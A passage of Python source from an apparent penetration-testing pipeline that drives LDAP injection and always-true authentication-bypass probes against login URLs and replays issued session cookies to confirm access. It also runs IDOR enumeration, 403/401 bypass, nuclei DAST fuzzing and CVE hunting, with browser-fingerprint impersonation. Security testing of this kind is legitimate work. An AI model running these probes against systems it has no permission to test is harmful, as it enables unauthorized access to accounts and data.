    Explicitly rejects known analytics/CSRF cookie names FIRST — a CSRF token
    is minted on every page load, including a failed one, and an analytics
    cookie has nothing to do with auth state, so neither is evidence of a new
    session regardless of whether its name also happens to contain a
    session-shaped substring (e.g. "token" in XSRF-TOKEN)."""
    lname = name.lower()
    if any(marker in lname for marker in _LDAP_NON_AUTH_COOKIE_NAME_MARKERS):
        return False
    return any(marker in lname for marker in _LDAP_SESSION_COOKIE_NAME_MARKERS)


def _ldap_response_looks_like_failure(response) -> bool:
    """Same un-failed shape check _ldap_bypass_verdict applies to the initial
    bypass response, reused to sanity-check the verification follow-up."""
    text = (response.text or "").lower()
    if response.status_code >= 400 or response.status_code in (301, 302, 303, 307, 308):
        return True
    return any(marker in text for marker in _LDAP_AUTH_FAILURE_MARKERS)


def _ldap_set_cookie_pairs(headers) -> dict:
    """Parse the Set-Cookie header value into {cookie_name: cookie_value}.
    Mirrors the module's existing single-Set-Cookie assumption (dict(headers)
    collapses duplicate header keys) — enough to detect a NEW or value-CHANGED
    session cookie between the baseline and the injection response. The name is
    returned in its real case so it can be replayed verbatim in the follow-up."""
    raw = dict(headers).get("Set-Cookie")
    if not raw:
        return {}
    name, _, value = raw.split(";")[0].partition("=")
    name = name.strip()
    return {name: value} if name else {}


_LDAP_DIVERGENCE_MIN_BYTES = 256
_LDAP_DIVERGENCE_MIN_RATIO = 0.15


def _ldap_responses_diverge(response, control) -> bool:
    """True when the WITH-cookie response differs from the no-cookie control in an
    authentication-MEANINGFUL way. Deliberately NOT byte-for-byte inequality:
    any page carrying a per-request CSRF token / timestamp / nonce differs
    between two fetches even when nothing was authenticated, which would let a
    benign ROTATED session cookie fake a bypass on every dynamic page (moving the
    old gameable gap rather than closing it). Accept only:
      - a status-code change (e.g. login/redirect/401 -> 200 authed),
      - a failure->non-failure flip (the cookie turned a failed control into a
        non-failure response), or
      - a body-size delta well beyond per-request token churn (an authenticated
        view differs from a login/search page by far more than a rotated token).
    Favours "candidate" over a false "confirmed" when the divergence is small —
    the correct bias for a fabrication-averse tool."""
    if response.status_code != control.status_code:
        return True
    if _ldap_response_looks_like_failure(control) and not _ldap_response_looks_like_failure(response):
        return True
    a = response.text or ""
    b = control.text or ""
    larger = max(len(a), len(b))
    if larger == 0:
        return False
    delta = abs(len(a) - len(b))
    return delta >= _LDAP_DIVERGENCE_MIN_BYTES and (delta / larger) >= _LDAP_DIVERGENCE_MIN_RATIO


def _ldap_bypass_verdict(client, url: str, response, baseline) -> str:
    """Classify an always-true LDAP filter-injection payload's response
    against the known-probe baseline as "confirmed", "candidate", or "clean".

    A response merely DIFFERING from baseline (ldap_injection_tester's own
    ``_looks_different_from``) is not proof of an auth bypass — that is what
    the RFC 4515 fuzz leads above already surface. An always-true payload's
    entire point is to make an authentication/search that normally FAILS
    appear to SUCCEED, so this requires the baseline to actually look like a
    failure first — mirrors nomore403_audit.calibrate_hits, which only counts
    a 2xx flip as a bypass when the baseline itself looked forbidden (401/403),
    and deliberately excludes redirects as ambiguous (no -r, no reliable
    Location signal, same reasoning nomore403_audit documents for its own
    30x exclusion).

    Tiering (never auto-confirm on a weak signal alone). A Set-Cookie header is
    NOT, by itself, proof — an unrelated analytics/CSRF cookie set on every page
    load (failed or not) would satisfy that trivially. This mirrors
    saml_xsw_tester.confirm_new_session's discipline: never trust a bare
    Set-Cookie; REPLAY the candidate cookie and only confirm on a genuinely
    authenticated-looking result. There is no equivalent "protected resource"
    for a login/search endpoint, so the follow-up re-fetches the SAME `url`.

    Fix Round 4 closed two opposite gaps in the earlier "new cookie the baseline
    didn't have + follow-up isn't failure-shaped" rule:
      * It gated the new-session test on the baseline having had NO cookie, which
        made "confirmed" unreachable whenever the baseline set any cookie
        (near-universal). Now we compare the session cookie's VALUE: a new OR
        value-CHANGED session-shaped cookie qualifies, regardless of whether the
        baseline also set one.
      * "follow-up isn't failure-shaped" was gameable — a bare login/search page
        is never failure-shaped, so ANY session-shaped cookie a visitor happens
        to get passed. Now the WITH-cookie follow-up must materially DIVERGE from
        a no-cookie CONTROL fetch of the same url (a benign cookie yields an
        identical page either way).
      - "confirmed" — response looks un-failed AND a session/auth-shaped cookie
        was issued whose VALUE is new or changed vs the baseline (not a known
        analytics/CSRF cookie) AND re-fetching `url` WITH that cookie both looks
        un-failed AND materially diverges from a no-cookie control of `url`.
      - "candidate" — response looks un-failed (2xx, no failure markers) but
        without corroborating VERIFIED session evidence (no new/changed session
        cookie, a non-session-shaped/reject-listed cookie name, a follow-up that
        still looks failed, or a follow-up indistinguishable from the no-cookie
        control) — a real lead, not proof.
      - "clean" — baseline didn't look like a failure to begin with (nothing
        to bypass), or the response still looks like a failure/error/redirect.
    """
    baseline_text = (baseline.text or "").lower()
    response_text = (response.text or "").lower()

    baseline_looks_failed = (
        baseline.status_code in (401, 403)
        or any(marker in baseline_text for marker in _LDAP_AUTH_FAILURE_MARKERS)
    )
    if not baseline_looks_failed:
        return "clean"

    if response.status_code >= 400 or response.status_code in (301, 302, 303, 307, 308):
        return "clean"
    if any(marker in response_text for marker in _LDAP_AUTH_FAILURE_MARKERS):
        return "clean"

    # A "new session" requires a Set-Cookie on the injection response whose NAME
    # looks session/auth-shaped (not a known analytics/CSRF cookie) AND whose
    # VALUE is genuinely new or CHANGED vs the baseline. Fix Round 4: compare the
    # cookie VALUE rather than gating on "the baseline had zero cookies" — that
    # earlier gate made "confirmed" UNREACHABLE the moment the baseline set any
    # cookie at all, which is near-universal (session/CSRF cookies are handed out
    # on unauthenticated GETs everywhere).
    baseline_cookies = _ldap_set_cookie_pairs(baseline.headers)
    response_cookies = _ldap_set_cookie_pairs(response.headers)
    new_session = None
    for name, value in response_cookies.items():
        if not _ldap_looks_like_session_cookie(name):
            # A known non-auth cookie (analytics/CSRF — never counted as signal)
            # or an ambiguous name that doesn't look session-shaped either way.
            continue
        if baseline_cookies.get(name) == value:
            # Identical session cookie the baseline already carried — a cookie
            # every visitor receives, not evidence of a NEW authenticated session.
            continue
        new_session = (name, value)
        break
    if new_session is None:
        # Response looked un-failed but there is no corroborating new/changed
        # session cookie — a real lead, not verified proof.
        return "candidate"

    # A session-shaped, value-changed cookie is necessary but NOT sufficient.
    # Prove it actually grants access: (1) re-fetch the SAME login/search url
    # WITH it attached and require a non-failure-shaped response, AND (2) require
    # that response to materially DIVERGE from a no-cookie control of the same
    # url. Fix Round 4: the divergence-vs-control check closes the gap where any
    # session-shaped cookie passed merely because a bare login page is never
    # failure-shaped — a benign session cookie every visitor gets yields the
    # SAME page with or without it. cookies={} is keyed by cookie NAME -> value
    # (httpx/requests/curl_cffi build the Cookie header verbatim from dict keys),
    # so the name/value are already split apart in `new_session`.
    cookie_name, cookie_value = new_session
    with_cookie = client.get(url, cookies={cookie_name: cookie_value})
    if _ldap_response_looks_like_failure(with_cookie):
        return "candidate"
    control = client.get(url)  # same url, NO injected cookie
    if not _ldap_responses_diverge(with_cookie, control):
        return "candidate"

    return "confirmed"


def run_ldap_injection(domain: str) -> bool:
    """RFC 4515 fuzz + blind oracle + always-true auth-bypass payloads —
    gated on stack fingerprint."""
    import ldap_injection_tester
    import tls_impersonation
    import cve as cve_module  # cve.py::detect_technologies is the existing, real
                               # tech-fingerprint source (parses httpx_full.txt's
                               # tech-detect bracket field + attack_surface.json
                               # tech_clusters) — there is no separate fingerprint-
                               # tag helper in hunt.py itself.

    log("phase", f"LDAP INJECTION: {domain}")
    recon_dir = _resolve_recon_dir(domain)
    techs = cve_module.detect_technologies(domain, recon_dir=recon_dir)
    fingerprint_tags = {name.lower() for name in techs.keys()}
    # friends full-tool review F8: tech tags alone never carry the LDAP markers, so
    # also feed the gate the crawled URLs — an ADFS/SSO/CAS login path is the signal
    # a blackbox scan actually observes for AD/LDAP-backed auth.
    ldap_urls = []
    try:
        urls_dir = os.path.join(recon_dir, "urls")
        if os.path.isdir(urls_dir):
            for _fn in os.listdir(urls_dir):
                if not _fn.endswith(".txt"):
                    continue
                with open(os.path.join(urls_dir, _fn), errors="replace") as _uf:
                    for _line in _uf:
                        _u = _line.strip()
                        if _u.startswith("http"):
                            ldap_urls.append(_u)
                        if len(ldap_urls) >= 5000:
                            break
                if len(ldap_urls) >= 5000:
                    break
    except OSError:
        pass
    if not ldap_injection_tester.looks_like_ldap_backed_auth(fingerprint_tags, urls=ldap_urls):
        log("info", "LDAP injection: no LDAP/AD signal (stack fingerprint, SSO/ADFS URL, or NTLM) — skipping")
        _brain_phase_complete("LDAP INJECTION", True,
                               detail=f"target={domain} skipped: stack fingerprint does not suggest LDAP-backed auth")
        return True
    if _brain and _brain.enabled:
        _brain.phase_start("LDAP INJECTION", f"target={domain}")

    findings_dir = _resolve_findings_dir(domain, create=True)
    ldap_dir = os.path.join(findings_dir, "ldap")
    os.makedirs(ldap_dir, exist_ok=True)

    # There is no dedicated login-form recon file (login-path detection today
    # only happens in-process inside vikramaditya.py's fingerprint_webapp, not
    # persisted for hunt.py to read) — filter the real urls/all.txt crawl output
    # for login-shaped paths instead, same approach _authz_select_pages already
    # uses for its own path filtering.
    all_urls_file = os.path.join(_resolve_recon_dir(domain), "urls", "all.txt")
    if not os.path.isfile(all_urls_file):
        _brain_phase_complete("LDAP INJECTION", False, detail=f"target={domain} no urls/all.txt from recon")
        return False

    _LOGIN_PATH_MARKERS = ("login", "signin", "sign-in", "sso", "auth")
    login_urls = [
        u for u in _collect_urls_from_file(all_urls_file, strip_query=False, limit=2000)
        if any(marker in u.lower() for marker in _LOGIN_PATH_MARKERS)
    ][:20]

    client = tls_impersonation.get_client(fingerprint="chrome124")
    param = "q"
    confirmed = 0
    fuzz_candidates = 0
    bypass_confirmed = 0
    bypass_candidates = 0
    out_path = os.path.join(ldap_dir, "findings.txt")
    waf_recorded = False
    for url in login_urls:
        baseline = client.get(url, params={param: "baseline_probe_value"})
        waf_recorded = _check_waf_block(findings_dir, url, baseline, waf_recorded)

        result = ldap_injection_tester.run_blind_oracle(client, url, param, baseline)
        if result.confirmed:
            confirmed += 1
            with open(out_path, "a") as f:
                f.write(f"[LDAP-INJECTION-CONFIRMED] {url} | {result.detail}\n")

        # RFC 4515 fuzz: an unescaped special character reaching the filter is
        # the signal this builder is FOR, but a single differing response only
        # proves "the character reached the filter unescaped" — not
        # exploitability — so this is always a lead, never an auto-confirm.
        for payload in ldap_injection_tester.build_rfc4515_fuzz_payloads():
            fuzz_response = client.get(url, params={param: payload})
            waf_recorded = _check_waf_block(findings_dir, url, fuzz_response, waf_recorded)
            if ldap_injection_tester._looks_different_from(fuzz_response, baseline):
                fuzz_candidates += 1
                with open(out_path, "a") as f:
                    f.write(f"[LDAP-FUZZ-CANDIDATE] {url} | payload={payload!r} "
                            f"response diverged from baseline (status {baseline.status_code} "
                            f"-> {fuzz_response.status_code})\n")

        # Always-true bypass payloads: the point is the login/search should
        # appear to SUCCEED where the baseline failed -- see
        # _ldap_bypass_verdict's docstring for the confirmed/candidate tiering.
        for payload in ldap_injection_tester.build_always_true_bypass_payloads(param):
            bypass_response = client.get(url, params={param: payload})
            waf_recorded = _check_waf_block(findings_dir, url, bypass_response, waf_recorded)
            verdict = _ldap_bypass_verdict(client, url, bypass_response, baseline)
            if verdict == "confirmed":
                bypass_confirmed += 1
                with open(out_path, "a") as f:
                    f.write(f"[LDAP-BYPASS-CONFIRMED] {url} | payload={payload!r} "
                            f"new session issued on an always-true filter injection\n")
            elif verdict == "candidate":
                bypass_candidates += 1
                with open(out_path, "a") as f:
                    f.write(f"[LDAP-BYPASS-CANDIDATE] {url} | payload={payload!r} "
                            f"baseline looked like a failed auth, response did not\n")

    _brain_phase_complete("LDAP INJECTION", True,
                           detail=(f"target={domain} confirmed={confirmed} "
                                   f"fuzz_candidates={fuzz_candidates} "
                                   f"bypass_confirmed={bypass_confirmed} "
                                   f"bypass_candidates={bypass_candidates}"),
                           artifacts={"ldap": ldap_dir})
    return True


# ── Existing pipeline ──────────────────────────────────────────────────────────
# Query-param name suffixes that look like an object identifier worth enumerating for IDOR
# (the value must also be a positive integer). Matches id, recordId, ClientID, feeRecordId,
# pageNo, refCode, etc.
_AUTHZ_ID_SUFFIX = ("id", "key", "no", "num", "ref", "code")


def _authz_recon_dir(domain: str, findings_dir: str) -> str:
    """Map a findings dir back to its sibling recon session dir (separate trees:
    findings/<domain>/sessions/<id> vs recon/<domain>/sessions/<id>)."""
    sid = os.path.basename(os.path.normpath(findings_dir))
    if sid and sid != domain and sid != "findings":
        return _recon_session_dir(domain, sid)
    return _recon_domain_root(domain)


def _authz_select_pages(all_urls_file: str, base_host: str, limit: int = 40) -> list[str]:
    """Distinct same-host PATHS from the crawl (urls/all.txt) to PII-scan. Pure file read."""
    out: list[str] = []
    seen: set[str] = set()
    for u in _collect_urls_from_file(all_urls_file, strip_query=True, limit=4000,
                                     filter_payloads=True):
        parsed = urlsplit(u)
        if base_host and parsed.netloc != base_host:
            continue
        path = parsed.path or "/"
        if path in seen:
            continue
        seen.add(path)
        out.append(path)
        if len(out) >= limit:
            break
    return out


def _authz_select_object_refs(params_file: str, base_host: str, per_param: int = 12,
                              max_groups: int = 6) -> list[str]:
    """Object-ref PATHS to enumerate for IDOR from urls/with_params.txt.

    Selects query params whose NAME looks like an object id and whose observed VALUE is a
    positive integer; for each distinct (path, param) emits path?param=1..per_param. The
    enumeration itself is gated downstream — idor_scanner only flags when >=2 refs return
    DISTINCT sensitive records — so over-selection here is conservative, not noisy. Pure file read.
    """
    from urllib.parse import parse_qsl
    groups: list[tuple[str, str]] = []
    seen_groups: set[tuple[str, str]] = set()
    for u in _collect_urls_from_file(params_file, require_query=True, limit=4000,
                                     filter_payloads=True):
        parsed = urlsplit(u)
        if base_host and parsed.netloc != base_host:
            continue
        for k, v in parse_qsl(parsed.query):
            if not v.isdigit():
                continue
            kl = k.lower()
            if (kl == "id" or kl.endswith(_AUTHZ_ID_SUFFIX)) and (parsed.path, k) not in seen_groups:
                seen_groups.add((parsed.path, k))
                groups.append((parsed.path, k))
        if len(groups) >= max_groups:
            break
    refs: list[str] = []
    for path, param in groups[:max_groups]:
        for i in range(1, per_param + 1):
            refs.append(f"{path}?{param}={i}")
    return refs


def _run_authz_audit(domain: str, findings_dir: str, cookie: str) -> int:
    """Best-effort authenticated authz/disclosure audit → <findings_dir>/authz/findings.json.

    Runs bfla_scanner (forced-browsing BFLA, differential-confirmed against an
    unauthenticated baseline) + the IDOR/PII detectors over the authenticated session and
    writes the reporter Method-1f shape that reporter.py Method 1i ingests. This is the
    authenticated authorization coverage Vikramaditya previously lacked.

    NEVER raises into the pipeline (a network/parse hiccup must not abort report
    generation). Opt out with VIK_NO_AUTHZ_AUDIT=1. Returns the finding count.
    """
    if not cookie or os.environ.get("VIK_NO_AUTHZ_AUDIT"):
        return 0
    try:
        import authz_audit
        import authz_audit_run
        base = domain if "://" in str(domain) else f"https://{domain}"
        base_host = urlsplit(base).netloc
        get = authz_audit_run.cookie_fetcher(base, cookie)
        unauth = authz_audit_run.cookie_fetcher(base, "")   # unauthenticated baseline (BFLA confirm)
        # Feed the audit from the crawl: forced-browsing BFLA over the admin wordlist, PII over
        # crawled authenticated pages (urls/all.txt), and IDOR enumeration over id-like params
        # (urls/with_params.txt). All three degrade gracefully when the crawl files are absent.
        urls_dir = os.path.join(_authz_recon_dir(domain, findings_dir), "urls")
        page_urls = _authz_select_pages(os.path.join(urls_dir, "all.txt"), base_host)
        object_refs = _authz_select_object_refs(os.path.join(urls_dir, "with_params.txt"), base_host)
        findings = authz_audit.audit(get, unauth_get=unauth,
                                     object_refs=object_refs or None,
                                     page_urls=page_urls or None)
        authz_audit.write_findings_json(findings, os.path.join(findings_dir, "authz"))
        if findings:
            log("ok", f"Authz audit: {len(findings)} authorization/disclosure finding(s) "
                      "→ authz/findings.json")
        return len(findings)
    except Exception as e:
        log("warn", f"Authz audit skipped ({str(e)[:80]})")
        return 0


def generate_reports(domain: str) -> int:
    findings_dir = _resolve_findings_dir(domain)
    # Authenticated authz/IDOR/PII audit — runs BEFORE the reporter reads findings_dir so the
    # findings fold into the report (Method 1i). Only when a --cookie session was verified.
    if _AUTHED_COOKIE:
        _run_authz_audit(domain, findings_dir, _AUTHED_COOKIE)
    if not os.path.isdir(findings_dir):
        log("warn", f"No findings for {domain}")
        return 0
    log("info", f"Generating reports: {domain}")
    script = os.path.join(SCRIPT_DIR, "reporter.py")
    report_dir = _resolve_reports_dir(domain, create=True)
    target_state_file = _target_state_path(domain)
    if _brain and _brain.enabled:
        _brain.phase_start("REPORTS", f"target={domain}")
    ok, output = run_cmd(
        f'TARGET_STATE_FILE="{target_state_file}" REPORTS_OUT_DIR="{report_dir}" python3 "{script}" "{findings_dir}"',
        watch_file=report_dir,
        watch_phase="REPORTS",
    )
    print(output)
    _brain_phase_complete(
        "REPORTS",
        ok,
        detail=f"target={domain}",
        artifacts={"reports": report_dir, "findings": findings_dir},
    )
    if not ok:
        log("warn", "Report generation failed; partial or existing reports are not fresh completion")
        return 0
    if os.path.isdir(report_dir):
        return len([f for f in os.listdir(report_dir)
                    if f.endswith(".md") and f != "SUMMARY.md"])
    return 0


def run_browser_scan(
    domain: str,
    findings_dir: str,
    headed: bool = False,
    model_override: str | None = None,
    session_id: str | None = None,
    allow_unsafe: bool = False,
    scope_lock: bool = False,
    enable_ai: bool = True,
) -> bool:
    """Run the optional real-browser validation phase safely."""
    phase_name = "BROWSER SCAN"
    if _brain and _brain.enabled:
        _brain.phase_start(
            phase_name,
            f"target={domain} headed={headed} session={session_id or 'legacy'}",
        )

    try:
        from browser_agent import BrowserAgent
    except ImportError:
        log("warn", "browser_agent.py not found — skipping browser phase")
        _brain_phase_complete(phase_name, False, detail=f"target={domain} import_error")
        return False

    log("phase", f"BROWSER SCAN: {domain}")
    try:
        agent = BrowserAgent(
            target=domain,
            findings_dir=findings_dir,
            headed=headed,
            model_override=model_override,
            session_id=session_id,
            allow_unsafe=allow_unsafe,
            scope_lock=scope_lock,
            enable_ai=enable_ai,
        )
        results = agent.run()
        total = sum(results.values()) if results else 0
        # v9.24 audit-fix (finding A): distinguish a legit no-op skip (browser-use
        # absent / no LLM → 0 tasks attempted) from total failure (every task
        # errored). BrowserAgent exposes _tasks_completed / _tasks_errored; when
        # results is empty AND tasks were attempted with completions==0, the phase
        # is degraded, not skipped — surface it so the dashboard renders ✗ (ERROR)
        # instead of hiding the phase behind a silent [OK].
        tasks_errored = int(getattr(agent, "_tasks_errored", 0) or 0)
        tasks_completed = int(getattr(agent, "_tasks_completed", 0) or 0)
        if not results and tasks_errored > 0 and tasks_completed == 0:
            reason = (f"all {tasks_errored} browser request(s) errored "
                      f"(0 completed) — browser phase produced no result")
            _mark_degraded("browser", reason)
            log("err", f"Browser scan degraded: {reason}")
            _brain_phase_complete(
                phase_name, False,
                detail=f"target={domain} headed={headed} degraded errors={tasks_errored}",
                artifacts={"findings": findings_dir},
            )
            return False
        # v10.6 audit-fix: a PARTIAL phase (some tasks completed, some errored)
        # returns findings but must NOT render as a clean ✓ — consume the
        # producer's agent.partial flag and mark the phase degraded so coverage
        # honestly reflects that some browser tasks failed.
        if getattr(agent, "partial", False):
            reason = (f"browser phase partial — {tasks_completed} task(s) completed, "
                      f"{tasks_errored} errored; findings may be incomplete")
            _mark_degraded("browser", reason)
            log("warn", f"Browser scan partial: {reason}")
            _brain_phase_complete(
                phase_name, bool(results),
                detail=(f"target={domain} headed={headed} PARTIAL "
                        f"completed={tasks_completed} errored={tasks_errored} findings={total}"),
                artifacts={"findings": findings_dir},
            )
            return bool(results)
        log("ok" if total else "info", f"Browser scan complete: {total} finding(s)")
        _brain_phase_complete(
            phase_name,
            bool(results),
            detail=f"target={domain} headed={headed} findings={total}",
            artifacts={"findings": findings_dir},
        )
        return bool(results)
    except Exception as exc:
        log("err", f"Browser scan failed: {exc}")
        # An exception escaping agent.run() is an unambiguous failure of a
        # requested phase — mark degraded so it renders ✗ rather than ∅.
        _mark_degraded("browser", f"browser phase raised: {exc}")
        _brain_phase_complete(phase_name, False, detail=f"target={domain} error={exc}")
        return False


def run_cve_hunt(domain: str) -> bool:
    log("info", f"CVE hunt: {domain}")
    script    = os.path.join(SCRIPT_DIR, "cve.py")
    recon_dir = _resolve_recon_dir(domain)
    recon_flag = f'--recon-dir "{recon_dir}"' if os.path.isdir(recon_dir) else ""
    findings_dir = _resolve_findings_dir(domain, create=True)
    cve_dir = os.path.join(findings_dir, "cves")
    os.makedirs(cve_dir, exist_ok=True)
    if _brain and _brain.enabled:
        _brain.phase_start("CVE HUNT", f"target={domain}")
    ok = run_live(
        f'FINDINGS_OUT_DIR="{findings_dir}" python3 "{script}" "{domain}" {recon_flag} --findings-dir "{findings_dir}"',
        timeout=CVE_HUNT_TIMEOUT,
        watch_file=cve_dir,
        watch_phase="CVE HUNT",
    )

    # ── cvemap: cross-reference live hosts against NVD/EPSS/Shodan CVE data ───
    # Installed: go install github.com/projectdiscovery/cvemap/cmd/cvemap@latest
    cvemap_bin = shutil.which("cvemap") or os.path.join(GOBIN, "cvemap")
    # v9.23 — cvemap >= v0.0.7 requires a ProjectDiscovery Cloud (PDCP) API key;
    # without it the binary exits with "api key cannot be empty", which previously
    # surfaced as a confusing rc=1 phase failure. Skip cleanly with a hint instead.
    pdcp_key = os.environ.get("PDCP_API_KEY") or os.environ.get("CVEMAP_API_KEY")
    if not os.path.exists(cvemap_bin):
        pass
    elif not pdcp_key:
        log("warn", "cvemap: skipped — no PDCP_API_KEY set "
                    "(get a free key at https://cloud.projectdiscovery.io, then "
                    "`export PDCP_API_KEY=...`)")
    else:
        cvemap_out   = os.path.join(cve_dir, "cvemap_results.txt")
        httpx_file   = os.path.join(recon_dir, "live", "httpx_full.txt")

        if os.path.exists(httpx_file):
            log("info", "cvemap: pulling EPSS-ranked critical/high CVEs (top 50, global)...")
            # -lsi -silent emits exactly one CVE-ID per line (no table header /
            # separator / banner chrome), so the count below is accurate. The
            # default table output counted every decorative row as a "CVE".
            run_live(
                f'"{cvemap_bin}" -severity critical,high -epss-score 0.5 '
                f'-limit 50 -lsi -silent -o "{cvemap_out}" 2>/dev/null',
                timeout=120,
                watch_file=cve_dir,
                watch_phase="CVE HUNT"
            )
            if os.path.exists(cvemap_out):
                hits = sum(1 for ln in open(cvemap_out)
                           if ln.strip().upper().startswith("CVE-"))
                if hits:
                    log("crit", f"cvemap: {hits} high-EPSS CVEs worth testing → {cvemap_out}")
    _brain_phase_complete(
        "CVE HUNT",
        ok,
        detail=f"target={domain}",
        artifacts={"cves": cve_dir},
    )
    return ok


def _host_in_scope(url: str, domain: str) -> bool:
    """True iff url's host is the target domain or a subdomain of it — the
    scope-safety gate for active phases. Rejects suffix-attacks (notexample.com)
    and example.com.evil.net; empty/unparseable host → out of scope.
    """
    host = (urlsplit(url).hostname or "").lower()
    dl = (domain or "").lower()
    return bool(host) and bool(dl) and (host == dl or host.endswith("." + dl))


def run_nuclei_dast(domain: str) -> bool:
    """Opt-in nuclei -dast fuzzing over recon's param URLs (NUCLEI_DAST=1).

    Turns on the fuzzing engine Vik ships but never runs (static tags only). Writes
    findings/dast/nuclei_dast.txt (reporter ingests at nuclei's severity). Default
    -ni (no OAST) so client req/resp is never exfiltrated to public interactsh;
    set NUCLEI_INTERACTSH_SERVER (+_TOKEN) for a self-hosted OOB.
    """
    import nuclei_dast
    recon_dir = _resolve_recon_dir(domain)
    params = os.path.join(recon_dir, "urls", "with_params.txt")
    findings_dir = _resolve_findings_dir(domain, create=True)
    out_dir = os.path.join(findings_dir, "dast")
    if _brain and _brain.enabled:
        _brain.phase_start("NUCLEI DAST", f"target={domain}")
    log("info", f"nuclei -dast fuzzing (param URLs): {domain}")
    try:
        res = nuclei_dast.run(
            params, out_dir, domain,
            timeout=int(os.environ.get("NUCLEI_DAST_TIMEOUT", "1800")),
            oob_server=os.environ.get("NUCLEI_INTERACTSH_SERVER") or None,
            oob_token=os.environ.get("NUCLEI_INTERACTSH_TOKEN") or None,
        )
    except Exception as exc:  # noqa: BLE001 — keep the pipeline resilient
        log("warn", f"nuclei -dast errored: {exc}")
        res = {"ran": False, "findings": 0, "reason": str(exc), "cve_warn": False}
    if res.get("cve_warn"):
        log("warn", "nuclei < 3.8.0 has GHSA-29rg-wmcw-hpf4 (template file-read) — "
                    "upgrade: brew upgrade nuclei")
    if not res.get("ran"):
        log("info", f"nuclei -dast skipped: {res.get('reason', 'n/a')}")
    else:
        n = res.get("findings", 0)
        if res.get("capped"):
            log("info", f"nuclei -dast capped input to {res.get('urls_scanned')} of "
                        f"{res.get('urls_total')} param URLs")
        if res.get("timed_out"):
            log("warn", f"nuclei -dast TIMED OUT — partial results ({n} finding(s) captured)")
        else:
            log("crit" if n else "info", f"nuclei -dast: {n} fuzzing finding(s)")
    _brain_phase_complete(
        "NUCLEI DAST",
        res.get("ran", False),
        detail=f"findings={res.get('findings', 0)}",
        artifacts={"dast": out_dir},
    )
    return True


def run_auth_bypass(domain: str) -> bool:
    """Calibrated 401/403 bypass audit (nomore403).

    Replaces fuzzer.py's uncalibrated first-200==HIGH routine. Runs nomore403
    against recon's forbidden URLs (live/status_403.txt + status_401.txt) and
    writes findings/auth_bypass/403_bypass_hits.txt with [403-BYPASS-CANDIDATE]
    leads — reporter-suppressed, so the brain/operator verify a real bypass
    rather than it auto-shipping CRITICAL via the auth_bypass template default.
    """
    import nomore403_audit
    recon_dir = _resolve_recon_dir(domain)
    targets = nomore403_audit.read_targets(recon_dir)
    if not targets:
        return True  # no forbidden URLs discovered — clean no-op
    # Scope safety: recon files are already scoped, but never actively fuzz a
    # crawler-discovered off-scope 403 (external OAuth/CDN/partner host).
    targets = [(u, s) for (u, s) in targets if _host_in_scope(u, domain)]
    if not targets:
        log("info", f"403 bypass: no in-scope forbidden URLs for {domain}")
        return True
    findings_dir = _resolve_findings_dir(domain, create=True)
    out_dir = os.path.join(findings_dir, "auth_bypass")
    if _brain and _brain.enabled:
        _brain.phase_start("403 BYPASS", f"target={domain} urls={len(targets)}")
    log("info", f"403/401 bypass audit (nomore403): {len(targets)} forbidden URL(s)")
    try:
        # Bounded per-URL timeout (default 180s) so a tarpit/WAF host can't stall the
        # phase for hours — 25 URLs x the 900s module default would be ~6h.
        res = nomore403_audit.audit(
            targets, out_dir, max_urls=25,
            timeout=int(os.environ.get("NOMORE403_TIMEOUT", "180")),
        )
    except Exception as exc:  # noqa: BLE001 — keep the pipeline resilient
        log("warn", f"403 bypass audit errored: {exc}")
        res = {"ran": False, "hits": 0, "urls_tested": 0, "reason": str(exc)}
    if not res.get("ran"):
        log("info", f"403 bypass audit skipped: {res.get('reason', 'n/a')}")
    else:
        n = res.get("hits", 0)
        # 'warn' not 'crit': these are reporter-suppressed CANDIDATE leads (may be a
        # login page / soft-200), so the console must not frame them as confirmed.
        log("warn" if n else "info",
            f"403 bypass: {n} calibrated candidate(s) from {res.get('urls_tested', 0)} URL(s)")
    _brain_phase_complete(
        "403 BYPASS",
        res.get("ran", False),
        detail=f"hits={res.get('hits', 0)} tested={res.get('urls_tested', 0)}",
        artifacts={"auth_bypass": out_dir},
    )
    return True


def run_fuzzer(domain: str, deep: bool = False) -> bool:
    log("info", f"Zero-day fuzzer: {domain}")
    script     = os.path.join(SCRIPT_DIR, "fuzzer.py")
    recon_dir  = _resolve_recon_dir(domain)
    deep_flag  = "--deep" if deep else ""
    recon_flag = f'--recon-dir "{recon_dir}"' if os.path.isdir(recon_dir) else ""
    zero_day_dir = os.path.join(_resolve_findings_dir(domain, create=True), "zero_day")
    os.makedirs(zero_day_dir, exist_ok=True)
    if _brain and _brain.enabled:
        _brain.phase_start("ZERO DAY", f"target={domain} deep={deep}")
    ok = run_live(
        f'python3 "{script}" "https://{domain}" {recon_flag} --findings-dir "{zero_day_dir}" {deep_flag}',
        timeout=ZERO_DAY_TIMEOUT,
        watch_file=zero_day_dir,
        watch_phase="ZERO DAY",
    )
    _brain_phase_complete(
        "ZERO DAY",
        ok,
        detail=f"target={domain} deep={deep}",
        artifacts={"zero_day": zero_day_dir},
    )
    return ok


# ── Status ─────────────────────────────────────────────────────────────────────
def show_status() -> None:
    print(f"\n{BOLD}{'='*60}{NC}")
    print(f"{BOLD}  VAPT Pipeline v4 — Status{NC}")
    print(f"{BOLD}{'='*60}{NC}\n")

    installed, missing = check_tools()
    readiness_gaps = check_tool_readiness(installed)
    installed_not_ready = {
        gap.get("tool", "") for gap in readiness_gaps
        if gap.get("tool", "") in installed
    }
    operational_count = len(installed) - len(installed_not_ready)
    total = len(TOOL_REGISTRY)
    bar_len = 30
    filled  = int(bar_len * len(installed) / total)
    bar     = f"{GREEN}{'█' * filled}{NC}{'░' * (bar_len - filled)}"
    print(f"  Binary presence: {bar} {len(installed)}/{total}")
    readiness_label = "READY" if not readiness_gaps and not missing else "NOT READY"
    print(f"  Operational tools: {operational_count}/{total} ({readiness_label})")
    if installed:
        print(f"  {GREEN}OK{NC}     : {', '.join(installed)}")
    if missing:
        print(f"  {RED}MISSING{NC}: {', '.join(missing)}")
        print(f"  {YELLOW}Hint{NC}   : python3 hunt.py --repair-tools")
    if readiness_gaps:
        print(f"  {YELLOW}READINESS GAPS{NC}:")
        for gap in readiness_gaps:
            print(f"    {gap.get('tool', 'unknown')}: {gap.get('reason', 'not operational')}")

    targets_file = os.path.join(TARGETS_DIR, "selected_targets.json")
    if os.path.exists(targets_file):
        with open(targets_file) as f:
            data = json.load(f)
        print(f"\n  Selected targets: {data.get('total_targets', 0)}")

    if os.path.isdir(RECON_DIR):
        domains = [d for d in os.listdir(RECON_DIR)
                   if os.path.isdir(os.path.join(RECON_DIR, d))]
        print(f"\n  Recon completed: {len(domains)} targets")
        print("  Host-priority counts below are reconnaissance priorities, not vulnerability severities.")
